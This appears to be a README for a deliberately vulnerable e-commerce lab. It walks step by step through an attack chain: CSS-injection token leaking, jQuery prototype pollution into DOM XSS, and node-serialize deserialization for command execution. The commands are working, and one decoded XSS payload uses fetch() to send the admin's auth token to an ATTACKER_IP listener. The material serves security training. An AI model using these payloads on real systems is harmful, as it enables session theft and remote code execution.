# Lab: Theme-Customizer Attack Chain

Intentionally vulnerable features for a lab. **Run only on isolated lab networks.
Do not expose these services to the internet.**

The chain is limited to the four phases below. It stops at proof of command
execution (`id`). It does not cover persistence, C2, or cloud metadata access.

| Phase | Bug class | Where it lives in the platform |
|---|---|---|
| 1. Recon | Info disclosure (versions, admin endpoints) | `GET /api/system/info`, `/vendor/jquery-3.3.1.min.js`, `/theme` |
| 2. CSS injection | Unsanitized CSS applied on an admin page that holds a secret | `POST /api/themes` → Admin → **Themes** tab (token field) |
| 3. Prototype pollution → DOM XSS | jQuery 3.3.1 deep `$.extend` + `.html()` sink | `AnnouncementBar` reads `?prefs=` JSON |
| 4. Insecure deserialization → RCE | `node-serialize` `unserialize()` on admin import | `POST /api/admin/themes/import` |

> Platform note: the backend is Node.js, so the Java `fastjson` library does not apply.
> Phase 4 uses `node-serialize` 0.0.4, which has the same bug class (untrusted data
> deserialized into executable code).

---

## 1. Start the platform

### Requirements
- Node.js 18+ and npm
- MySQL 8 or MariaDB on `127.0.0.1:3306`
- Chromium (for the admin bot)

### Database
`db.js` looks for `database/seed.sql`, which does not exist. The repo has
`database/fakedata.sql` instead. Import the schema and seed data manually:

```bash
mysql -u root -p < database/schema.sql
mysql -u root -p < database/fakedata.sql
```

Demo admin: `admin@store.com` / `admin123`. Customer for testing: `sarah@example.com` / `password123`.

### Backend (port 8000)
```bash
cd express_backend
cp .env.example .env        # set DB_PASSWORD
npm install
npm start
```

### Frontend (port 5173)
```bash
cd E_commerce_frontEnd
npm install
npm run dev -- --host 0.0.0.0
```

The frontend calls `http://localhost:8000/api` (hard-coded in `src/api/client.js`).
For a three-VM lab, change `API_BASE_URL` to the victim's IP before running the
frontend on another host.

### Attacker listener (port 9000)
```bash
cd lab-attacks/css-leak
node listener.js
```

### Admin bot (port 7000, simulated admin)
```bash
cd lab-attacks/admin-bot
npm install
FRONTEND_URL=http://localhost:5173 API_URL=http://localhost:8000/api \
CHROME_PATH=/usr/bin/chromium node bot.js
```

The bot logs in once as the admin, then reuses that token on every visit, like a real
admin session. It accepts only relative paths on the lab frontend.

---

## 2. Phase 1: Recon

```bash
# Version fingerprint (dependency and frontend library versions)
curl -s http://localhost:8000/api/system/info

# jQuery version from the bundle header
curl -s http://localhost:5173/vendor/jquery-3.3.1.min.js | head -c 80; echo

# Admin-only endpoints: expect 401 without a token, 403 for a customer token
curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8000/api/admin/themes
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://localhost:8000/api/admin/themes/import

# Theme feature (the customizer page exists in the SPA)
curl -s -o /dev/null -w '%{http_code}\n' http://localhost:5173/theme
```

Expected: jQuery `3.3.1`, `node-serialize` `0.0.4`, and the admin endpoints
returning 401 or 403 without an admin token.

---

## 3. Phase 2: CSS injection → admin token leak

**Goal:** leak the admin's API token one character at a time with attribute
selectors on `input[value^=…]`. The Themes tab shows the token in a readonly
field, and pending theme CSS is applied to that page.

1. Register an attacker account, or use a customer:
   ```bash
   curl -s -X POST http://localhost:8000/api/auth/register -H 'Content-Type: application/json' \
     -d '{"name":"Mallory","email":"mallory@example.com","password":"pw12345"}'
   ```
2. Generate round 1 and submit it as a theme:
   ```bash
   cd lab-attacks
   node css-leak/generate-css.js expr_tok_1_ http://ATTACKER_IP:9000 > round.css
   ATTACKER_TOKEN=<token from step 1>
   node -e 'console.log(JSON.stringify({name:"Round 1",css:require("fs").readFileSync("round.css","utf8")}))' > body.json
   curl -s -X POST http://localhost:8000/api/themes \
     -H "Authorization: Bearer $ATTACKER_TOKEN" -H 'Content-Type: application/json' --data @body.json
   ```
3. Trigger the admin: `curl -X POST http://localhost:7000/visit -H 'Content-Type: application/json' -d '{"path":"/admin"}'`
4. Read the leak: `node css-leak/generate-css.js --read css-leak/leaks.log` prints the
   prefix so far. Each round, repeat steps 2–4 with the new prefix:
   `node css-leak/generate-css.js <prefix> http://ATTACKER_IP:9000 > round.css`

Each round adds one character. The token format is `expr_tok_<userId>_<base36 timestamp>`,
so after `expr_tok_1_` the rest is about 8 characters.

Why it works: the Themes tab applies pending CSS oldest-first, so the newest round
wins the cascade. Each rule that matches the real token requests
`/c/<prefix+char>` from the listener.

---

## 4. Phase 3: Prototype pollution → DOM XSS → session theft

**Goal:** pollute `Object.prototype` through jQuery 3.3.1's deep `$.extend`
(CVE-2019-11358). The polluted `message` reaches `.html()`, which fires XSS in the
admin's session and sends the token from `localStorage` to the listener.

Generate the link:
```bash
cd lab-attacks
node make-payloads.js ATTACKER_IP http://VICTIM_IP:5173
```
The first line printed is the XSS URL. It has this shape:
```
http://VICTIM_IP:5173/?prefs=%7B%22__proto__%22%3A%7B%22message%22%3A...
```
Decoded payload (for reference):
```json
{"__proto__": {"message": "<img src=x onerror=\"fetch('http://ATTACKER_IP:9000/steal?t='+encodeURIComponent(localStorage.getItem('auth_token')))\">"}}
```

Deliver it to the admin bot (or open it in the admin's browser):
```bash
curl -X POST http://localhost:7000/visit -H 'Content-Type: application/json' \
  -d '{"path":"/?prefs=<URL-encoded part>"}'
```
Check the listener log for `GET /steal?t=expr_tok_1_…`.

Control check: open the same page without `?prefs=`. The default banner text shows,
and no `/steal` request is made.

---

## 5. Phase 4: Insecure deserialization → command execution

**Goal:** with the admin token, reach `unserialize()` through the theme bundle
import. A `_$$ND_FUNC$$_` entry is evaluated, so the server runs the command and
returns its output in the response. Stop at `id`.

```bash
cd lab-attacks
node make-payloads.js ATTACKER_IP http://VICTIM_IP:5173 | tail -1
# replace <ADMIN_TOKEN> with the token from phase 3 or 2, then run it
```

Expected response includes:
```json
"parsed": { "x": "uid=1000(...) gid=1000(...) ...\n" }
```

The same bundle can be pasted into the admin **Import theme bundle** form.

Without an admin token the endpoint returns `401`. With a customer token it returns `403`.

---

## Full chain (summary)

1. Recon: `/api/system/info` gives `node-serialize` 0.0.4 and jQuery 3.3.1. The admin endpoints return 401/403.
2. Submit a theme with CSS-leak round(s). The admin bot opens **Themes**, and the listener shows the admin token characters one by one.
3. Send the `?prefs=` XSS link to the admin bot. The listener receives the admin session token.
4. Use the admin token against `/api/admin/themes/import` to run `id`. Stop there.

---

## Notes and limits
- Themes and tokens are in-memory on the backend. Restarting the backend clears them.
  Store data (users, products, orders) is persisted in MySQL.
- `lab-attacks/css-leak/leaks.log` contains captured tokens. Do not commit it (`*.log`
  is already in `.gitignore`).
- Prototype pollution persists only in the tab where it runs.
